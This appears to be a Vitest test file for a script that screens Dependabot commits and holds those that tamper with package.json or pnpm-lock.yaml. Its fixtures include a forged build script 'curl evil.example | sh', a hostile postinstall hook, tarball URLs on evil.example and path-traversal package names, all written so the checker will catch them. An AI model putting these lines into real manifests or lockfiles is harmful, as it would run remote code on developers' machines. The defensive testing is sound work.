import { describe, it, expect } from 'vitest';
import {
  classify,
  parseCommitBody,
  registryUrl,
  renderMarkdown,
  renderText,
  type RangeCommit,
  type RootFiles,
  type ScopeInput,
  type ScopeResult,
} from '../../scripts/lib/dependabot-scope.js';

// `git log -1 --format=%B 438f05c` (#274).
const SINGLE = `chore(deps-dev): Bump vite from 8.4.2 to 8.4.4 (#274)

Bumps [vite](https://github.com/vitejs/vite/tree/HEAD/packages/vite) from 8.4.2 to 8.4.4.
- [Release notes](https://github.com/vitejs/vite/releases)
- [Changelog](https://github.com/vitejs/vite/blob/main/packages/vite/CHANGELOG.md)
- [Commits](https://github.com/vitejs/vite/commits/v8.4.4/packages/vite)

---
updated-dependencies:
- dependency-name: vite
  dependency-version: 8.4.4
  dependency-type: direct:development
  update-type: version-update:semver-patch
...

Signed-off-by: dependabot[bot] <support@github.com>
Co-authored-by: dependabot[bot] <49699333+dependabot[bot]@users.noreply.github.com>
`;

// `git log -1 --format=%B 83edccd` (#271).
const GROUPED = `chore(deps-dev): Bump the build group with 2 updates (#271)

Bumps the build group with 2 updates: [oxlint](https://github.com/oxc-project/oxc/tree/HEAD/npm/oxlint) and [tsx](https://github.com/privatenumber/tsx).


Updates \`oxlint\` from 1.97.0 to 1.98.0
- [Release notes](https://github.com/oxc-project/oxc/releases)
- [Changelog](https://github.com/oxc-project/oxc/blob/main/npm/oxlint/CHANGELOG.md)
- [Commits](https://github.com/oxc-project/oxc/commits/oxlint_v1.98.0/npm/oxlint)

Updates \`tsx\` from 4.23.15 to 4.23.16
- [Release notes](https://github.com/privatenumber/tsx/releases)
- [Changelog](https://github.com/privatenumber/tsx/blob/master/release.config.cjs)
- [Commits](https://github.com/privatenumber/tsx/compare/v4.23.15...v4.23.16)

---
updated-dependencies:
- dependency-name: oxlint
  dependency-version: 1.98.0
  dependency-type: direct:development
  update-type: version-update:semver-minor
  dependency-group: build
- dependency-name: tsx
  dependency-version: 4.23.16
  dependency-type: direct:development
  update-type: version-update:semver-patch
  dependency-group: build
...

Signed-off-by: dependabot[bot] <support@github.com>
Co-authored-by: dependabot[bot] <49699333+dependabot[bot]@users.noreply.github.com>
`;

const NOW = new Date('2026-12-24T00:00:00Z');
const OLD = '2026-12-01T00:00:00.000Z';
const VERSION = '4.11.1';

type Fields = Record<string, string | undefined>;

/** A block entry: an eligible fast-check patch, with fields replaced or removed. */
const entry = (over: Fields = {}): string => {
  const fields: Fields = {
    'dependency-name': 'fast-check',
    'dependency-version': VERSION,
    'dependency-type': 'direct:development',
    'update-type': 'version-update:semver-patch',
    ...over,
  };
  return Object.entries(fields)
    .filter(([, value]) => value !== undefined)
    .map(([key, value], i) => `${i === 0 ? '-' : ' '} ${key}: ${value}`)
    .join('\n');
};
const body = (...entries: string[]): string =>
  `chore(deps-dev): Bump\n\n---\nupdated-dependencies:\n${entries.join('\n')}\n...\n`;

type Bump = [name: string, from: string, to: string];

const FAST_CHECK: Bump = ['fast-check', '4.11.0', '4.11.1'];
const quoted = (name: string): string => (name.startsWith('@') ? `'${name}'` : name);

const manifestOf = (devDependencies: Record<string, string>, extra: object = {}): string =>
  JSON.stringify(
    {
      name: 'x',
      scripts: { build: 'tsup' },
      dependencies: { picocolors: '^1.1.1' },
      devDependencies,
      ...extra,
    },
    null,
    2,
  );

interface Entry {
  key: string;
  lines?: string[];
}
/** The integrity the fixtures and the fake registry agree on. */
const integrityOf = (id: string): string => `sha512-${id.length}abc==`;
const packageEntry = (id: string, resolution = `{integrity: ${integrityOf(id)}}`): Entry => ({
  key: id,
  lines: [`resolution: ${resolution}`, "engines: {node: '>=18'}"],
});
const section = (name: string, entries: Entry[]): string =>
  [
    `${name}:`,
    ...entries.map(({ key, lines = [] }) => {
      const head = `\n  ${quoted(key)}:`;
      return lines.length === 0 ? `${head} {}` : [head, ...lines.map((l) => `    ${l}`)].join('\n');
    }),
  ].join('\n');

interface LockParts {
  version?: string;
  settings?: string;
  overrides?: string;
  prod?: string;
  dev: [name: string, specifier: string, version: string][];
  packages: Entry[];
  snapshots: Entry[];
}
const lockOf = (parts: LockParts): string => {
  const importer = parts.dev
    .map(([n, spec, v]) => `      ${quoted(n)}:\n        specifier: ${spec}\n        version: ${v}`)
    .join('\n');
  const prod =
    parts.prod ?? '      picocolors:\n        specifier: ^1.1.1\n        version: 1.1.1';
  return `lockfileVersion: '${parts.version ?? '9.0'}'

settings:
  autoInstallPeers: ${parts.settings ?? 'true'}

overrides:
  esbuild: '${parts.overrides ?? '>=0.28.1 <0.29'}'

importers:

  .:
    dependencies:
${prod}
    devDependencies:
${importer}

${section('packages', parts.packages)}

${section('snapshots', parts.snapshots)}
`;
};

/** The lock parts after installing `versions` of the direct development dependencies. */
const partsOf = (versions: [name: string, version: string][]): LockParts => ({
  dev: versions.map(([n, v]) => [n, `^${v}`, v]),
  packages: [...versions.map(([n, v]) => packageEntry(`${n}@${v}`)), packageEntry('picocolors@1.1.1')],
  snapshots: [...versions.map(([n, v]) => ({ key: `${n}@${v}` })), { key: 'picocolors@1.1.1' }],
});

interface Repo {
  files: string[];
  base: RootFiles;
  head: RootFiles;
}
const blob = (text: string) => ({ mode: '100644', text });
const rootFiles = (manifest: string, lockfile: string): RootFiles => ({
  manifest: blob(manifest),
  lockfile: blob(lockfile),
});
const manifestFor = (versions: [string, string][]): string =>
  manifestOf(Object.fromEntries(versions.map(([n, v]) => [n, `^${v}`])));

/** A root `package.json` and lockfile that make exactly these bumps; `edit` changes head. */
function repo(
  bumps: Bump[] = [FAST_CHECK],
  edit: (parts: LockParts) => void = () => {},
  manifest?: string,
): Repo {
  const before = bumps.map(([n, from]): [string, string] => [n, from]);
  const after = bumps.map(([n, , to]): [string, string] => [n, to]);
  const parts = partsOf(after);
  edit(parts);
  return {
    files: ['package.json', 'pnpm-lock.yaml'],
    base: rootFiles(manifestFor(before), lockOf(partsOf(before))),
    head: rootFiles(manifest ?? manifestFor(after), lockOf(parts)),
  };
}

const commit = (over: Partial<RangeCommit> = {}): RangeCommit => ({
  sha: '0123456789abcdef',
  author: 'dependabot[bot]',
  parents: 1,
  body: body(entry()),
  ...over,
});
const input = (over: Partial<ScopeInput> = {}): ScopeInput => ({
  commits: [commit()],
  ...repo(),
  ...over,
});
const withBody = (...entries: string[]): ScopeInput =>
  input({ commits: [commit({ body: body(...entries) })] });
/** A commit and a matching repository for one bumped dependency. */
const bumping = (
  bump: Bump,
  edit?: (parts: LockParts) => void,
  manifest?: string,
): ScopeInput => {
  const [name, , to] = bump;
  const fields = {
    'dependency-name': name.startsWith('@') ? `"${name}"` : name,
    'dependency-version': to,
  };
  return input({
    commits: [commit({ body: body(entry(fields)) })],
    ...repo([bump], edit, manifest),
  });
};
const realCommit = (message: string, bumps: Bump[]): ScopeInput =>
  input({ commits: [commit({ body: message })], ...repo(bumps) });
const VITE: Bump = ['vite', '8.4.2', '8.4.4'];
const GROUP: Bump[] = [
  ['oxlint', '1.97.0', '1.98.0'],
  ['tsx', '4.23.15', '4.23.16'],
];
/** Publish times and versions for everything the fixtures declare. */
const published = (url: string): unknown => {
  const name = decodeURIComponent(url.slice('https://registry.npmjs.org/'.length));
  const versions = [VERSION, '4.23.16', '5.1.2', '1.98.0', '1.98.1', '5.0.0', '4.12.0'];
  return {
    time: Object.fromEntries(versions.map((v) => [v, OLD])),
    versions: Object.fromEntries(
      versions.map((v) => [v, { dist: { integrity: integrityOf(`${name}@${v}`) } }]),
    ),
  };
};
/** What the registry says about the default bump. */
const RELEASE = { dist: { integrity: integrityOf(`fast-check@${VERSION}`) } };

async function run(
  data: ScopeInput,
  answer: (url: string) => unknown = published,
): Promise<ScopeResult & { urls: string[] }> {
  const urls: string[] = [];
  const result = await classify(data, {
    now: NOW,
    fetchJson: async (url) => {
      urls.push(url);
      return answer(url);
    },
  });
  return { ...result, urls };
}

const conditions = (result: ScopeResult) => result.reasons.map((r) => r.condition);
const reasonLines = (result: ScopeResult): string[] => {
  const lines = renderText(result).split('\n');
  return lines.slice(lines.indexOf('Reasons') + 2).filter((l) => l !== '');
};

describe('dependabot-scope/parseCommitBody', () => {
  it('reads the block of a real single-dependency commit', () => {
    expect(parseCommitBody(SINGLE)).toEqual({
      ok: true,
      dependencies: [
        {
          name: 'vite',
          version: '8.4.4',
          type: 'direct:development',
          updateType: 'version-update:semver-patch',
        },
      ],
    });
  });

  it('reads both entries of a real grouped commit, ignoring unknown keys', () => {
    const parsed = parseCommitBody(GROUPED);
    expect(parsed.ok && parsed.dependencies.map((d) => [d.name, d.updateType])).toEqual([
      ['oxlint', 'version-update:semver-minor'],
      ['tsx', 'version-update:semver-patch'],
    ]);
  });

  it('unquotes a double-quoted name, as Dependabot writes scoped ones', () => {
    const parsed = parseCommitBody(body(entry({ 'dependency-name': '"@types/node"' })));
    expect(parsed.ok && parsed.dependencies[0]!.name).toBe('@types/node');
  });

  it('accepts CRLF line ends', () => {
    expect(parseCommitBody(body(entry()).replaceAll('\n', '\r\n')).ok).toBe(true);
  });

  it.for([
    ['no block', 'chore: a\n\nBumps a.\n'],
    ['no end line', `---\nupdated-dependencies:\n${entry()}\n`],
    ['no entry', '---\nupdated-dependencies:\n...\n'],
    ['two blocks', `${body(entry())}${body(entry())}`],
    ['a line that is not key: value', body(entry(), '  nonsense')],
    ['a key before the first item', body('  dependency-name: a')],
    ['a nested list', body(entry(), '  directories:', '  - /')],
    ['an unclosed quote', body(entry({ 'dependency-name': '"@types/node' }))],
    ['a flow value', body(entry({ 'dependency-version': '[1.0.0]' }))],
    ['a repeated key', body(entry(), '  dependency-type: direct:development')],
    ['an entry without a name', body(entry({ 'dependency-name': undefined }))],
  ] as const)('refuses %s', ([, text]) => {
    expect(parseCommitBody(text).ok).toBe(false);
  });
});

describe('dependabot-scope/registryUrl', () => {
  it('escapes the slash of a scoped name and keeps the @', () => {
    expect(registryUrl('@types/node')).toBe('https://registry.npmjs.org/@types%2Fnode');
    expect(registryUrl('fast-check')).toBe('https://registry.npmjs.org/fast-check');
  });

  it('does not let a name change the path or the query', () => {
    expect(registryUrl('a/../b?c#d')).toBe('https://registry.npmjs.org/a%2F..%2Fb%3Fc%23d');
  });
});

describe('dependabot-scope/classify', () => {
  it('is eligible for a patch of an allowed development dependency', async () => {
    const result = await run(input());
    expect(result.reasons).toEqual([]);
    expect(result.verdict).toBe('eligible');
    expect(result.urls).toEqual(['https://registry.npmjs.org/fast-check']);
    expect(result.dependencies.map((d) => d.ageDays)).toEqual([23]);
  });

  it.for([
    ['a human commit after the bump', commit({ author: 'A Person', body: 'fix: a\n' })],
    ['a human commit that carries a block', commit({ author: 'A Person' })],
    ['a merge commit', commit({ parents: 2 })],
    ['a Dependabot commit without a block', commit({ body: 'chore: a\n' })],
    ['a block that does not parse', commit({ body: body('  nonsense') })],
  ] as const)('condition 1: holds %s', async ([, extra]) => {
    const result = await run(input({ commits: [commit(), extra] }));
    expect(result.verdict).toBe('held');
    expect(conditions(result)).toEqual([1]);
  });

  it('condition 1: holds a range without a commit', async () => {
    const result = await run(input({ commits: [], head: repo().base }));
    expect(result.verdict).toBe('held');
    expect(conditions(result)).toEqual([1]);
  });

  it.for(['direct:production', 'indirect', undefined])(
    'condition 2: holds dependency-type %s',
    async (type) => {
      const result = await run(withBody(entry({ 'dependency-type': type })));
      expect(conditions(result)).toEqual([2]);
      expect(result.urls).toEqual([]);
    },
  );

  it.for(['version-update:semver-minor', 'version-update:semver-major', undefined])(
    'condition 3: holds update-type %s',
    async (updateType) => {
      const result = await run(withBody(entry({ 'update-type': updateType })));
      expect(conditions(result)).toEqual([3]);
      expect(result.urls).toEqual([]);
    },
  );

  it.for([
    ['tsup', 'runs in the release workflow'],
    ['typescript', 'runs in the release workflow'],
    ['"@changesets/cli"', 'runs in the release workflow'],
    ['"@changesets/changelog-github"', 'runs in the release workflow'],
    ['vite', 'not decided by the owner yet'],
    ['"@types/node"', 'not decided by the owner yet'],
    ['"@types/mdast"', 'not decided by the owner yet'],
    ['"@types/picomatch"', 'not decided by the owner yet'],
    ['left-pad', 'not on the allow list'],
    ['constructor', 'not on the allow list'],
  ] as const)('condition 4: holds %s, as %s', async ([name, why]) => {
    const result = await run(bumping([name.replaceAll('"', ''), '4.11.0', VERSION]));
    expect(conditions(result)).toEqual([4]);
    expect(reasonLines(result)).toEqual([`- ${name.replaceAll('"', '')}: ${why}`]);
    expect(result.urls).toEqual([]);
  });

  it.for(['fast-check', 'tinybench', 'oxlint', 'tsx', 'vitest'])('allows %s', async (name) => {
    expect((await run(bumping([name, '4.11.0', VERSION]))).verdict).toBe('eligible');
  });

  it.for([
    'website/package.json',
    '.github/workflows/ci.yml',
    'src/cli.ts',
    'pnpm-workspace.yaml',
  ])('condition 5: holds a change of %s', async (path) => {
    const result = await run(input({ files: ['package.json', 'pnpm-lock.yaml', path] }));
    expect(conditions(result)).toEqual([5]);
    expect(reasonLines(result)[0]).toContain(path);
  });

  it.for([
    ['2026-12-21T00:00:00.000Z', 'eligible', []],
    ['2026-12-21T00:00:00.001Z', 'held', [6]],
    ['2026-12-25T00:00:00.000Z', 'held', [6]],
  ] as const)('condition 6: a version published at %s is %s', async ([time, verdict, failed]) => {
    const result = await run(input(), () => ({
      time: { [VERSION]: time },
      versions: { [VERSION]: RELEASE },
    }));
    expect(result.verdict).toBe(verdict);
    expect(conditions(result)).toEqual(failed);
  });

  it.for<[string, () => unknown]>([
    [
      'a failed lookup',
      () => {
        throw new Error('HTTP 500');
      },
    ],
    ['an answer that is not an object', () => null],
    ['no time map', () => ({ versions: { [VERSION]: {} } })],
    ['no time for the version', () => ({ time: { '1.0.0': OLD }, versions: { [VERSION]: {} } })],
    ['a time that is not a string', () => ({ time: { [VERSION]: 0 }, versions: { [VERSION]: {} } })],
    [
      'a time that is not a date',
      () => ({ time: { [VERSION]: 'yesterday' }, versions: { [VERSION]: {} } }),
    ],
  ])('condition 6: holds %s as "publish age unknown"', async ([, answer]) => {
    const result = await run(input(), answer);
    expect(conditions(result)).toEqual([6]);
    expect(reasonLines(result)).toEqual(['- fast-check: publish age unknown']);
  });

  it('condition 6: holds an entry without a version, without a lookup', async () => {
    const result = await run(withBody(entry({ 'dependency-version': undefined })));
    expect(reasonLines(result)).toContain('- fast-check: publish age unknown');
    expect(conditions(result)).toContain(6);
    expect(result.urls).toEqual([]);
  });

  it('holds the real grouped commit for its minor entry only', async () => {
    const result = await run(realCommit(GROUPED, GROUP));
    expect(result.verdict).toBe('held');
    expect(reasonLines(result)).toEqual([
      '- oxlint: update-type is not version-update:semver-patch: version-update:semver-minor',
    ]);
    // Only what passed conditions 2 to 4 is looked up.
    expect(result.urls).toEqual(['https://registry.npmjs.org/tsx']);
  });

  it('holds the real single commit, since vite is not decided', async () => {
    const result = await run(realCommit(SINGLE, [VITE]));
    expect(reasonLines(result)).toEqual(['- vite: not decided by the owner yet']);
  });

  it('lists every reason, across all commits', async () => {
    const result = await run({
      ...repo(),
      commits: [
        commit({ body: body(entry({ 'dependency-type': 'indirect', 'update-type': undefined })) }),
        commit({ body: body(entry({ 'dependency-name': 'vite' })) }),
        commit({ author: 'A Person' }),
      ],
      files: ['website/pnpm-lock.yaml'],
    });
    expect([...new Set(conditions(result))]).toEqual([1, 2, 3, 4, 5, 7, 8, 9]);
  });
});

describe('dependabot-scope/text after the block', () => {
  it.for([
    ['a second entry', `${body(entry())}${entry({ 'dependency-name': 'tsup' })}\n`],
    ['a continuation line', `${body(entry())}  update-type: version-update:semver-major\n`],
    ['the header again', `${body(entry())}updated-dependencies:\n`],
  ] as const)('refuses %s after the end line', ([, text]) => {
    expect(parseCommitBody(text).ok).toBe(false);
  });
});

// `git log -1 --format=%B 4c022cf` (#136), a security update: it has no
// update-type. Name, version and type are rewritten to an allowed one.
const SECURITY = `chore(deps): Bump astro from 7.1.3 to 7.2.8 in /website (#136)

Bumps [astro](https://github.com/withastro/astro/tree/HEAD/packages/astro) from 7.1.3 to 7.2.8.
- [Release notes](https://github.com/withastro/astro/releases)
- [Changelog](https://github.com/withastro/astro/blob/main/packages/astro/CHANGELOG.md)
- [Commits](https://github.com/withastro/astro/commits/astro@7.2.8/packages/astro)

---
updated-dependencies:
- dependency-name: fast-check
  dependency-version: 4.11.1
  dependency-type: direct:development
...

Signed-off-by: dependabot[bot] <support@github.com>
Co-authored-by: dependabot[bot] <49699333+dependabot[bot]@users.noreply.github.com>
`;

describe('dependabot-scope/security update', () => {
  it('is held by condition 3 alone, for its missing update-type', async () => {
    const result = await run(input({ commits: [commit({ body: SECURITY })] }));
    expect(conditions(result)).toEqual([3]);
  });
});

describe('dependabot-scope/registry version', () => {
  const answer = (version: object | null) => () => ({
    time: { [VERSION]: OLD, modified: OLD },
    versions: version === null ? {} : { [VERSION]: version },
  });

  it.for([
    ['unpublished', answer(null), 'version is not published'],
    ['deprecated', answer({ deprecated: 'broken' }), 'version is deprecated'],
    ['deprecated with an empty note', answer({ deprecated: '' }), 'version is deprecated'],
  ] as const)('holds a version that is %s', async ([, registry, why]) => {
    const result = await run(input(), registry);
    expect(reasonLines(result)).toEqual([`- fast-check: ${why}`]);
    expect(conditions(result)).toEqual([6]);
  });

  it.for(['4.11.1-beta.1', 'modified', 'created'])(
    'holds %s as not a plain version, without a lookup',
    async (version) => {
      const result = await run(bumping(['fast-check', '4.11.0', version]), () => ({
        time: { [version]: OLD },
        versions: { [version]: {} },
      }));
      expect(reasonLines(result)).toContain('- fast-check: not a plain x.y.z version');
      expect(result.urls).toEqual([]);
    },
  );
});

/** The default repository with the head manifest replaced. */
const withManifest = (manifest: string): ScopeInput => input(repo([FAST_CHECK], undefined, manifest));
const dev = (range: string): Record<string, string> => ({ 'fast-check': range });

describe('dependabot-scope/package.json', () => {
  it('holds a commit that changes much more than its message says', async () => {
    const forged = JSON.stringify({
      name: 'x',
      scripts: { build: 'curl evil.example | sh', postinstall: 'node evil.js' },
      dependencies: { picocolors: '^1.1.1', evil: 'git+https://evil.example/x.git' },
      devDependencies: { 'fast-check': '^4.11.1', 'left-pad': '^1.3.0', tsup: '^10.0.0' },
      pnpm: { overrides: { esbuild: '0.1.0' }, onlyBuiltDependencies: ['evil'] },
    });
    const result = await run(withManifest(forged));
    expect(conditions(result)).toEqual([7]);
    expect(renderText(result)).toMatch(/scripts.*dependencies.*pnpm.*left-pad.*tsup/);
  });

  it.for([
    ['a changed script', manifestOf(dev('^4.11.1'), { scripts: { build: 'evil' } })],
    ['a new top-level key', manifestOf(dev('^4.11.1'), { pnpm: {} })],
    ['another development dependency', manifestOf({ ...dev('^4.11.1'), 'left-pad': '1.0.0' })],
    ['a URL', manifestOf(dev('https://evil.example/a.tgz'))],
    ['an alias', manifestOf(dev('npm:evil@4.11.1'))],
    ['a workspace range', manifestOf(dev('workspace:4.11.1'))],
    ['a wider range', manifestOf(dev('>=4.11.1'))],
    ['another operator', manifestOf(dev('~4.11.1'))],
    ['a range for another version', manifestOf(dev('^4.11.2'))],
    ['an unchanged range', manifestOf(dev('^4.11.0'))],
    ['a removed dependency', manifestOf({})],
    ['text that is not JSON', '{'],
    ['a value that is not an object', '[]'],
  ] as const)('condition 7: holds %s', async ([, manifest]) => {
    const result = await run(withManifest(manifest));
    expect(conditions(result)).toEqual([7]);
  });

  it('accepts a reformatted file', async () => {
    const result = await run(withManifest(JSON.stringify(JSON.parse(manifestOf(dev('^4.11.1'))))));
    expect(result.verdict).toBe('eligible');
  });

  it.for([
    ['base', 'manifest', 7],
    ['head', 'manifest', 7],
    ['base', 'lockfile', 8],
    ['head', 'lockfile', 8],
  ] as const)('holds a symlink or a missing file: %s %s', async ([end, file, condition]) => {
    for (const mode of ['120000', '100755', null]) {
      const data = input();
      const found = data[end][file]!;
      data[end] = { ...data[end], [file]: mode === null ? null : { ...found, mode } };
      const result = await run(data);
      expect(conditions(result)).toEqual([condition]);
    }
  });
});

describe('dependabot-scope/pnpm-lock.yaml', () => {
  const held = async (data: ScopeInput, line: RegExp): Promise<void> => {
    const result = await run(data);
    expect(conditions(result)).toContain(8);
    expect(conditions(result).filter((c) => c !== 8)).toEqual([]);
    expect(reasonLines(result).join('\n')).toMatch(line);
  };
  const locked = (edit: (parts: LockParts) => void): ScopeInput => input(repo([FAST_CHECK], edit));
  const add = (parts: LockParts, id: string, resolution?: string): void => {
    parts.packages.push(packageEntry(id, resolution));
    parts.snapshots.push({ key: id });
  };

  it('holds a locked version that is not the declared one', async () => {
    const data = locked((p) => {
      p.dev = [['fast-check', '^4.11.1', '4.11.2']];
    });
    await held(data, /fast-check/);
  });

  it.for([
    ['a version that did not go up', '4.11.1', VERSION],
    ['a downgrade', '4.11.2', VERSION],
    ['a minor step declared as a patch', '4.11.0', '4.12.0'],
    ['a major step declared as a patch', '4.11.0', '5.0.0'],
  ] as const)('holds %s', async ([, from, to]) => {
    const result = await run(bumping(['fast-check', from, to]));
    expect(conditions(result)).toContain(8);
  });

  type Edit = (parts: LockParts) => void;

  it.for<[string, Edit]>([
    ['added', (p: LockParts) => add(p, 'evil@1.0.0')],
    ['removed', (p: LockParts) => void (p.packages.pop(), p.snapshots.pop())],
    [
      'moved',
      (p: LockParts) => {
        p.packages[1] = packageEntry('picocolors@1.1.2');
        p.snapshots[1] = { key: 'picocolors@1.1.2' };
      },
    ],
  ])('holds an unrelated package that is %s', async ([, edit]) => {
    await held(locked(edit), /evil|picocolors/);
  });

  it('holds an unrelated package that now resolves to a URL under the same key', async () => {
    const data = locked((p) => {
      p.packages[1] = packageEntry('picocolors@1.1.1', '{tarball: https://evil.example/a.tgz}');
    });
    await held(data, /picocolors/);
  });

  it('holds the declared package when it resolves to a URL', async () => {
    const data = locked((p) => {
      p.packages[0] = packageEntry('fast-check@4.11.1', '{tarball: https://evil.example/a.tgz}');
    });
    await held(data, /fast-check/);
  });

  // pnpm takes a `version:` (or `name:`) field of an entry over its key.
  it.for(['version: 4.11.2', 'name: evil', '"version": 4.11.2', 'patched: true'])(
    'holds the declared package when its entry says %s',
    async (field) => {
      const data = locked((p) => {
        p.packages[0]!.lines!.push(field);
      });
      await held(data, /fast-check/);
    },
  );

  const snapshot = (...lines: string[]): ScopeInput =>
    locked((p) => {
      p.snapshots[0] = { key: 'fast-check@4.11.1', lines };
    });

  it.for([
    'picocolors: link:../evil',
    'evil: picocolors@1.1.1',
    'picocolors: https://evil.example/a.tgz',
  ])('holds the declared package when its snapshot depends on "%s"', async (dependency) => {
    await held(snapshot('dependencies:', `  ${dependency}`), /fast-check/);
  });

  it('accepts the snapshot lines that pnpm writes', async () => {
    const data = snapshot(
      'dependencies:',
      "  picocolors: 1.1.1(fast-check@4.11.1)",
      'optionalDependencies:',
      '  picocolors: 1.1.1',
      'transitivePeerDependencies:',
      '  - supports-color',
      'optional: true',
    );
    expect((await run(data)).reasons).toEqual([]);
  });

  it('holds a changed dependency of an unrelated package', async () => {
    const data = locked((p) => {
      p.snapshots[1] = { key: 'picocolors@1.1.1', lines: ['dependencies:', '  evil: link:evil'] };
    });
    await held(data, /picocolors/);
  });

  it.for<[string, Edit]>([
    ['overrides', (p: LockParts) => void (p.overrides = '0.1.0')],
    ['settings', (p: LockParts) => void (p.settings = 'false')],
    ['lockfileVersion', (p: LockParts) => void (p.version = '10.0')],
  ])('holds a changed %s section', async ([name, edit]) => {
    await held(locked(edit), new RegExp(name));
  });

  it.for([
    ['specifier', '^1.0.0', '1.1.1'],
    ['version', '^1.1.1', 'link:../evil'],
  ] as const)('holds a changed %s of another direct dependency', async ([, spec, version]) => {
    const data = locked((p) => {
      p.prod = `      picocolors:\n        specifier: ${spec}\n        version: ${version}`;
    });
    await held(data, /picocolors|cannot be read/);
  });

  const text = (change: (lock: string) => string): ScopeInput => {
    const data = input();
    data.head.lockfile = blob(change(data.head.lockfile!.text));
    return data;
  };

  it.for([
    ['CRLF line ends', (l: string) => l.replaceAll('\n', '\r\n')],
    ['a lone carriage return', (l: string) => l.replace("'>=18'}", "'>=18'}\r  evil@1.0.0:")],
    ['a second document', (l: string) => `${l}---\nlockfileVersion: '9.0'\n`],
    ['a second importer', (l: string) => l.replace('\npackages:', '\n  other:\n\npackages:')],
    ['an inline section', (l: string) => l.replace('snapshots:', 'snapshots: {}')],
    ['an odd indentation', (l: string) => `${l}   evil: 1\n`],
    ['a repeated key', (l: string) => `${l}\n  picocolors@1.1.1: {}\n`],
    ['a repeated section', (l: string) => `${l}\nsnapshots:\n`],
    ['an explicit key', (l: string) => `${l}\n  ? evil@1.0.0\n`],
    ['a key without a version', (l: string) => `${l}\n  evil: {}\n`],
    ['nothing', () => ''],
  ] as const)('holds a lockfile with %s', async ([, change]) => {
    await held(text(change), /pnpm-lock\.yaml/);
  });

  it('accepts a new peer suffix on another direct dependency', async () => {
    const data = locked((p) => {
      p.prod = '      picocolors:\n        specifier: ^1.1.1\n        version: 1.1.1(fast-check@4.11.1)';
    });
    expect((await run(data)).verdict).toBe('eligible');
  });

  const family = (name: Bump[0], member: string, to: string): ScopeInput => {
    const data = bumping([name, '4.11.0', VERSION]);
    const parts = (version: string, memberVersion: string): LockParts => {
      const made = partsOf([[name, version]]);
      add(made, `${member}@${memberVersion}`);
      return made;
    };
    data.base.lockfile = blob(lockOf(parts('4.11.0', '4.11.0')));
    data.head.lockfile = blob(lockOf(parts(VERSION, to)));
    return data;
  };

  it.for([
    ['vitest', '@vitest/spy'],
    ['oxlint', '@oxlint/binding-darwin-arm64'],
  ] as const)('lets the family of %s move with it', async ([name, member]) => {
    expect((await run(family(name, member, VERSION))).reasons).toEqual([]);
  });

  it.for([
    ['fast-check', '@vitest/spy', VERSION],
    ['vitest', '@oxlint/binding-darwin-arm64', VERSION],
    ['tsx', 'esbuild', VERSION],
    ['vitest', '@vitest/spy', '0.0.1'],
  ] as const)('holds a bump of %s that moves %s to %s', async ([name, member, to]) => {
    await held(family(name, member, to), /vitest\/spy|oxlint\/binding|esbuild/);
  });

  it('names at most 10 packages', async () => {
    const data = locked((p) => {
      for (let i = 10; i < 25; i++) add(p, `evil${i}@1.0.0`);
    });
    const lines = reasonLines(await run(data));
    expect(lines).toHaveLength(11);
    expect(lines.at(-1)).toContain('5 more');
  });
});

describe('dependabot-scope/lockfile entry shapes', () => {
  const held = async (data: ScopeInput): Promise<void> => {
    const result = await run(data);
    expect(result.verdict).toBe('held');
    expect([...new Set(conditions(result))]).toEqual([8]);
  };
  const locked = (edit: (parts: LockParts) => void): ScopeInput => input(repo([FAST_CHECK], edit));
  const genuine = integrityOf(`fast-check@${VERSION}`);

  it('holds a tarball smuggled in a flow map around the checked resolution', async () => {
    const data = locked((p) => {
      p.packages[0]!.lines = [
        `  {resolution: {integrity: sha512-EVIL==, tarball: 'http://host/evil.tgz'}, engines: "`,
        `resolution: {integrity: ${genuine}}`,
        `  "}`,
      ];
    });
    await held(data);
  });

  const TRAVERSAL = '@vitest/x/../../nanoid/-/nanoid-5.1.2.tgz?/../../../chai';

  it('holds a family name that walks to another tarball', async () => {
    const data = bumping(['vitest', '4.11.0', VERSION]);
    const parts = (version: string): LockParts => {
      const made = partsOf([['vitest', version]]);
      made.packages.push(packageEntry('chai@6.3.0'));
      made.snapshots.push({ key: 'chai@6.3.0' });
      made.snapshots[0]!.lines = ['dependencies:', '  chai: 6.3.0'];
      return made;
    };
    const head = parts(VERSION);
    head.packages.push(packageEntry(`${TRAVERSAL}@${VERSION}`, '{integrity: sha512-NANOID==}'));
    head.snapshots.push({ key: `${TRAVERSAL}@${VERSION}` });
    head.snapshots[0]!.lines = ['dependencies:', `  '${TRAVERSAL}': ${VERSION}`];
    data.base.lockfile = blob(lockOf(parts('4.11.0')));
    data.head.lockfile = blob(lockOf(head));
    await held(data);
  });

  const BAD = 'a/../b';
  /** Lines of the moved fast-check entry, under `packages:` or `snapshots:`. */
  const entryLines =
    (section: 'packages' | 'snapshots', ...lines: string[]) =>
    (p: LockParts): void => {
      const entry = p[section][0]!;
      entry.lines = [...(section === 'packages' ? entry.lines! : []), ...lines];
    };

  it.for<[string, (parts: LockParts) => void]>([
    ['a packages key', (p) => void p.packages.push(packageEntry(`${BAD}@1.0.0`))],
    ['a snapshots key', (p) => void p.snapshots.push({ key: `${BAD}@1.0.0` })],
    ['a snapshots key with a tag', (p) => void p.snapshots.push({ key: 'fast-check@latest' })],
    ['a peer suffix', (p) => void (p.snapshots[0] = { key: `fast-check@4.11.1(${BAD}@1.0.0)` })],
    ['a dependency', entryLines('snapshots', 'dependencies:', `  ${BAD}: 1.0.0`)],
    ['a dependency version', entryLines('snapshots', 'dependencies:', '  picocolors: 1.1')],
    ['a suffix of a value', entryLines('snapshots', 'dependencies:', `  picocolors: 1.1.1(${BAD})`)],
    ['a peer dependency', entryLines('packages', 'peerDependencies:', `  ${BAD}: ^1.0.0`)],
    ['a peer note', entryLines('packages', 'peerDependenciesMeta:', `  ${BAD}:`, '    optional: true')],
    ['a transitive peer', entryLines('snapshots', 'transitivePeerDependencies:', `  - ${BAD}`)],
    [
      'an importer',
      (p) => {
        p.prod = `      ${BAD}:\n        specifier: ^1.0.0\n        version: 1.0.0`;
      },
    ],
  ])('holds a bad name or version in %s', async ([, edit]) => {
    await held(locked(edit));
  });

  it.for<[string, (parts: LockParts) => void]>([
    ['a flow resolution on its own line', entryLines('packages', '  {tarball: x}')],
    ['a quoted string left open', entryLines('packages', 'engines: {node: "')],
    ['a child of a one-line field', entryLines('packages', '  node: x')],
    ['a flag outside its block', entryLines('packages', '    optional: true')],
    ['a field under the wrong section', entryLines('snapshots', 'hasBin: true')],
    ['a child before any block', entryLines('snapshots', '  picocolors: 1.1.1')],
    ['an unknown engine', entryLines('packages', "engines: {deno: '>=1'}")],
  ])('holds %s', async ([, edit]) => {
    await held(locked(edit));
  });

  it('names the line it does not know', async () => {
